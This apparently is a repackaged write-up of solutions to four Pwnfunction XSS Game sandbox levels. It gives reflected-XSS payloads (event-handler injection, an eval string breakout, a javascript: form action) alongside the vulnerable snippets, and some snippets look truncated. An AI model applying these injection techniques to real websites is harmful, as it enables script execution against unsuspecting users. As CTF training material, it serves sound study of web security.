# Pwnfunction XSS Game solutions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-931FEE7325BADF73`
> Repository: jesusgavancho/obsidian
> Original path: labs/web/pwnfn.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/web/pwnfn.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

My solution: https://sandbox.pwnfunction.com/warmups/ma-spaghet.html?somebody=onload=alert(1337)>

## Concept

My solution: https://sandbox.pwnfunction.com/warmups/ma-spaghet.html?somebody=onload=alert(1337)>

## Objective

Reproduce the documented solution for Pwnfunction XSS Game solutions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Ma Spaghet!
- Jefff
- Ugandan Knuckles
- Ricardo Milos

## Phases

### analysis: Ma Spaghet!

My solution: https://sandbox.pwnfunction.com/warmups/ma-spaghet.html?somebody=onload=alert(1337)>

Documented artifact:

    spaghet.innerHTML = (new URL(location).searchParams.get('somebody') || "Somebody") + " Toucha Ma Spaghet!"

### analysis: Jefff

I tried concatenation where %2b is +: https://sandbox.pwnfunction.com/warmups/jefff.html?jeff=abc"%2b"xyz Then got a working payload: https://sandbox.pwnfunction.com/warmups/jefff.html?jeff="%2balert(1337)%2b" Intended solution: "-alert(1337)-"

Documented artifact:

    let jeff = (new URL(location).searchParams.get('jeff') || "JEFFF")
    let ma = ""
    eval(`ma = "Ma name ${jeff}"`)
    setTimeout(_ => {
        maname.innerText = ma
    }, 1000)

### analysis: Ugandan Knuckles

My solution (same as rxss-angles-encoded in portswigger): " autofocus onfocus="alert(1337) Intended solution: "onfocus=alert(1337) autofocus="

Documented artifact:

    let wey = (new URL(location).searchParams.get('wey') || "do you know da wey?");
    wey = wey.replace(/[<>]/g, '')
    uganda.innerHTML = ``

### analysis: Ricardo Milos

Spent a lot of time hacking the wrong parameter milos instead use ricardo. My solution: https://sandbox.pwnfunction.com/warmups/ricardo.html?ricardo=javascript:alert(1337) Intended solution: javascript:alert(1337)

Documented artifact:

    

    ricardo.action = (new URL(location).searchParams.get('ricardo') || '#')
    setTimeout(_ => {
        ricardo.submit()
    }, 2000)

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `labs/web/pwnfn.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/web/pwnfn.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
